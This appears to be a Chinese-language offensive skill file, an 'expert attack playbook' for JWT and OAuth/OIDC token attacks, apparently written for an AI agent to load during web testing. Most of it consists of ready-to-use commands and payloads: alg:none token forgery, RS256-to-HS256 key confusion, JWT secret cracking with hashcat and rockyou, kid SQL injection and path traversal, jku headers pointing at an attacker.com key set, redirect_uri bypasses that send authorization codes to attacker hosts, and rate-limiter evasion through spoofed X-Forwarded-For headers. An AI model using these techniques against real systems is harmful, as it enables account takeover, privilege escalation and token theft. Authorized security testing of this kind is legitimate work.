---
name: jwt-oauth-token-attacks
description: >-
  JWT/OAuth/OIDC 攻击——token 信任、签名算法、密钥处理、claim 滥用，或 redirect_uri/state/nonce/PKCE/scope/aud/iss/账号绑定配置错误时用。
category: web
layer: technique
tags: [technique, web, jwt, oauth, token]
---

# 技能：JWT 与 OAuth 2.0 Token 攻击 — 专家攻击剧本

> **加载判据**：专家级认证 token 攻击。

## 1. JWT 剖析

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
└─────────────────────┘ └────────────────────────────┘ └──────────────────────────────────────────┘
         HEADER                     PAYLOAD                           SIGNATURE
```

**在终端中解码**：
```bash
echo "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9" | base64 -d
# → {"alg":"HS256","typ":"JWT"}

echo "eyJ1c2VySWQiOjEyMzQsInJvbGUiOiJ1c2VyIn0" | base64 -d
# → {"userId":1234,"role":"user"}
```

**常见 claim 目标**（修改以提升权限）：
```json
{
  "role": "admin",
  "isAdmin": true,
  "userId": OTHER_USER_ID,
  "email": "victim@target.com",
  "sub": "admin",
  "permissions": ["admin", "write", "delete"],
  "tier": "premium"
}
```## 2. 攻击 1 — 算法 none（alg:none）

当算法为 "none"/"None"/"NONE" 时，服务器不校验签名：

```bash
# Burp JWT Editor / python-jwt attack:
# Step 1: Decode header
echo '{"alg":"HS256","typ":"JWT"}' | base64 → old_header

# Step 2: Create new header
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' | tr '/+' '_-'

# Step 3: Modify payload (e.g., role → admin):
echo -n '{"userId":1234,"role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-'

# Step 4: Construct token with empty signature:
HEADER.PAYLOAD.
# OR:
HEADER.PAYLOAD
```

**工具（jwt_tool）**：
```bash
python3 jwt_tool.py JWT_TOKEN -X a
# → 自动生成 alg:none 变体
```## 3. 攻击 2 — RS256 到 HS256 密钥混淆

**当服务器使用 RS256 时**（非对称 —— RSA 私钥签名，公钥验证）：
- 服务器的公钥通常可以发现（JWKS endpoint、`/certs`、源代码）
- 攻击：告诉服务器"这是 HS256" → 服务器**以公钥作为 secret** 验证 HS256 HMAC

```bash
# Step 1: Obtain public key (PEM format)
# From: /api/.well-known/jwks.json → convert to PEM
# From: /certs endpoint
# From: OpenSSL extraction from HTTPS cert

# Step 2: Use jwt_tool to sign with HS256 using public key as secret:
python3 jwt_tool.py JWT_TOKEN -X k -pk public_key.pem

# Step 3: Manually:
# Modify header: {"alg":"HS256","typ":"JWT"}
# 用 PEM 公钥字节作为密钥，对整个 header.payload 做 HMAC-SHA256 签名
```## 4. 攻击 3 — JWT SECRET 暴力破解

使用弱 secret 的基于 HMAC 的 JWT（HS256/HS384/HS512）：

```bash
# hashcat (fast):
hashcat -a 0 -m 16500 "JWT_TOKEN_HERE" /usr/share/wordlists/rockyou.txt

# john:
echo "JWT_TOKEN_HERE" > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt

# jwt_tool:
python3 jwt_tool.py JWT_TOKEN -C -d /path/to/wordlist.txt
```

**可手工尝试的常见弱 secret**：
```
secret, password, 123456, qwerty, changeme, your-256-bit-secret,
APP_NAME, app_name, production, jwt_secret, SECRET_KEY
```## 5. 攻击 4 — kid（Key ID）注入

`kid` header 参数指定用哪个密钥进行验证。未做净化 = 注入：

### kid SQL 注入
```json
{"alg":"HS256","kid":"' UNION SELECT 'attacker_controlled_key' FROM dual--"}
```
如果后端查询 SQL：`SELECT key FROM keys WHERE kid = 'INPUT'`  
结果：HMAC key = `'attacker_controlled_key'` → 可以伪造任何使用该值签名的 payload。

### kid 路径遍历（文件读取）
```json
{"alg":"HS256","kid":"../../../../dev/null"}
```
服务器读取 `/dev/null` 作为 key → 空字符串 → 用空 HMAC 签名 token。

```json
{"alg":"HS256","kid":"../../../../etc/hostname"}
```
服务器读取 hostname 作为 key → 用 hostname 字符串签名伪造 token。
## 6. 攻击 5 — jku / x5u Header 注入

`jku` 指向 JSON Web Key Set URL。如果未列入白名单：
```json
{"alg":"RS256","jku":"https://attacker.com/malicious-jwks.json","kid":"my-key"}
```

**设置**：
```bash
# Generate RSA key pair:
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem

# Create JWKS:
python3 -c "
import json, base64, struct
# ... (use python-jwcrypto or jwt_tool to export JWKS)
"

# 在 attacker.com/malicious-jwks.json 托管恶意 JWKS
# 用攻击者的私钥签名 JWT
# 服务器拉取攻击者的 JWKS → 用攻击者的公钥验证 → 接受
```

**jwt_tool 自动化**：
```bash
python3 jwt_tool.py JWT -X s -ju https://attacker.com/malicious-jwks.json
```## 7. OAUTH 2.0 — 缺少 state 参数（CSRF）

state 参数用于防止 OAuth 中的 CSRF。如果缺失：

```
Attack:
1. Click "Login with Google" → OAuth starts → intercept the redirect URL:
   https://accounts.google.com/oauth2/auth?client_id=APP_ID&redirect_uri=https://target.com/callback&state=MISSING_OR_PREDICTABLE&code=...

2. 获取授权码（在兑换之前停止）
3. Craft URL: https://target.com/oauth/callback?code=ATTACKER_CODE
4. Victim clicks that URL → their session binds to ATTACKER's OAuth identity
→ 账户接管
```## 8. OAUTH — REDIRECT_URI 绕过

授权码被发送到 `redirect_uri`。如果校验较弱：

### redirect_uri 中的开放重定向
```
Original: redirect_uri=https://target.com/callback
Attack:   redirect_uri=https://target.com/callback/../../../attacker.com
          redirect_uri=https://attacker.com.target.com/callback
          redirect_uri=https://target.com@attacker.com/callback
```

### 部分路径匹配
```
Whitelist: https://target.com/callback
Attack: https://target.com/callback%2f../admin (URL path confusion)
        https://target.com/callbackXSS (prefix match only)
```

### Localhost / 开发重定向
```
redirect_uri=http://localhost/steal
redirect_uri=urn:ietf:wg:oauth:2.0:oob  (mobile apps)
```## 9. OAUTH — IMPLICIT FLOW TOKEN 窃取

Implicit flow：token 通过 URL fragment `#access_token=...` 发送

**Fragment 泄露场景**：
- 重定向到攻击者页面：fragment 可通过 `document.referrer` 或目标页面中的 `<script>window.location.href</script>` 访问
- 开放重定向：`redirect_uri=https://target.com/open-redirect?url=https://attacker.com` → fragment 中的 token 落到攻击者的页面
## 10. OAUTH — SCOPE 提升

请求比授权码中授权的 scope 更大的范围：
```
Authorized scope: read:profile
Attack: During token exchange, add scope=admin or scope=read:admin
→ Does server grant requested scope or issued scope?
```## 11. TOKEN 泄露向量

### Referer 头
URL 中的 token → 页面加载外部资源 → Referer 泄露 token：
```
https://target.com/dashboard#access_token=TOKEN
→ HTML loads: <img src="https://analytics.third-party.com/track">
→ Referer: https://target.com/dashboard#access_token=TOKEN
→ analytics.third-party.com 在 Referer 日志中看到 token
```

### 服务器日志
通过查询参数发送的 access token 被存储在：
```
/var/log/nginx/access.log
/var/log/apache2/access.log
ELB/ALB logs (AWS)
CloudFront logs
CDN logs
```## 12. JWT 测试清单

```
□ 解码 header 与 payload（两部分分别 base64 解码）
□ 识别算法：HS256/RS256/ES256/none
□ 篡改 payload 字段（role、userId、isAdmin）→ 签名同步改
□ 测 alg:none → 直接删掉签名
□ 若为 RS256：取公钥 → 尝试 RS256→HS256 密钥混淆
□ 若为 HS256：用 hashcat/rockyou 爆破
□ 查 kid 参数 → 试 SQL 注入 + 路径穿越
□ 查 jku/x5u 头 → 指向攻击者 JWKS
□ 测登出后 token 是否仍可用
□ 测过期 token 是否被接受（exp 声明）
□ 对比 token 放 GET 参数（日志泄露）与放头的差异
```## 13. OAUTH 测试清单

```
□ 授权请求中是否有 state 参数
□ state 是否缺失、静态、可预测，或未绑定到用户会话
□ 测 redirect_uri 操纵（开放重定向、前缀匹配、路径混淆、遗留 localhost）
□ token 能否被交换多次
□ 测 token 交换过程中的 scope 提升
□ Implicit flow：查 token 是否落在 Referer/浏览器历史
□ PKCE：code_challenge 能否绕过，code_verifier 能否为空
□ 测授权码重用（code 必须一次性）
□ 测账号绑定滥用：把 OAuth 账号链到同邮箱的既有账号
□ 查 provider 混淆：该用 Google 的地方改用 Apple ID 绑定
□ OIDC：ID token 回调时 nonce 是否缺失或未校验
□ OIDC：aud / iss 校验是否薄弱，token 能否跨客户端复用
```

### 13.1 OIDC 专属校验（nonce / aud / iss）

OAuth 流程若叠加 OpenID Connect，多出三个校验点，缺一个就能伪造身份：

| 校验点 | 缺失时的后果 | 验证方法 |
|---|---|---|
| `nonce` | ID token 可重放，攻击者拿自己的 token 打受害者会话 | 回调时删掉 nonce 或换一个，看 OP 与 RP 是否报错 |
| `aud`（audience） | 甲客户端的 token 能在乙客户端用，跨租户越权 | 取 A 应用的 ID token，投给 B 应用的 API |
| `iss`（issuer） | 接受任意签发方，含攻击者自建 IdP | 换 issuer 或改 `iss` 值，看是否仍验签通过 |

**分诊顺序**：① 抓一次完整往返（authorize → callback → token 交换 → logout）；② 用篡改过的 `state`、`nonce`、`redirect_uri` 重放 callback；③ 对比 SPA、移动端、Web 三个客户端，找校验最松的那个；④ 检查 A 邮箱的 provider 账号能否重绑到 B 本地账号。
## 14. 认证边界上的速率限制与批量滥用

Token 测试不止于伪造。同样的登录/验证端点通常还信任额外的身份信号，而其限流器可能以攻击者可控的值为键。

### 14.1 Header 身份欺骗

```text
X-Forwarded-For: 1.2.3.4
X-Real-IP: 5.6.7.8
Forwarded: for=9.9.9.9
User-Agent: <rotate>
/api/login → /API/login → //api//login → /api/login/..;/
```

如果其中任何一项改变了有效的客户端身份（不同的锁定桶、不同的限流窗口、"异常位置"提示），则限流器可绕过 —— 通过该 header 重试整个暴力破解 / OTP 猜测家族。

### 14.2 批量滥用

- 在一个请求中放入登录、验证或密码重置变更的数组
- 带不同 ID 的批量对象抓取（A-B 方法：见 IDOR 技能）
- 在一个 GraphQL 文档中重复 OTP / 重置调用

按 **HTTP 请求** 而不是逻辑尝试来计数限流器：一个携带 100 个操作的请求通常只算 1 次。

### 14.3 常可写的 Claim

```text
role  isAdmin  admin  verified  plan  tier  permissions  org  owner  tenantId
```

在注册、个人资料更新、邀请接受，以及任何回显请求体的 PATCH 中尝试这些字段。若某字段被接受 ⇒ 重新登录，检查伪造的 claim 是否出现在新签发的 token 中。
